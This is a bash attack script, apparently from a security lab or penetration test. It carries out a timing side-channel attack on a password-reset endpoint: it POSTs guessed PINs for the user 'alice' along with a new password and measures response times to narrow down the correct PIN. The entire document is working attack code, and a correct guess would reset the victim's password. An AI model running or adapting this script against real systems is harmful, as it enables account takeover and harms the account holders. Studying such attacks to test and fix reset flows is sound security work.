#!/usr/bin/env bash
# Timing side-channel against reset-PIN verification (source explicitly notes
# "Vulnerability: Timing attack possible in PIN verification" -- no constant-time
# comparison). Measures response time for a range of guessed PINs to look for a
# timing signal that could narrow down the correct value digit-by-digit.
TARGET=${1:-192.0.2.141}
echo "[PinTimingAttack] Measuring reset-pin verification timing across guesses..."
for pin in 000 111 222 333 444 555 666 777 888 999; do
  t0=$(date +%s.%N)
  curl -s --max-time 8 -X POST "http://$TARGET:8083/api/v1/reset-password" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"alice\",\"reset_pin\":\"$pin\",\"new_password\":\"Probe#12345\"}" \
    -o /dev/null
  t1=$(date +%s.%N)
  python3 -c "print(f'pin=$pin elapsed={$t1 - $t0:.4f}s')"
done
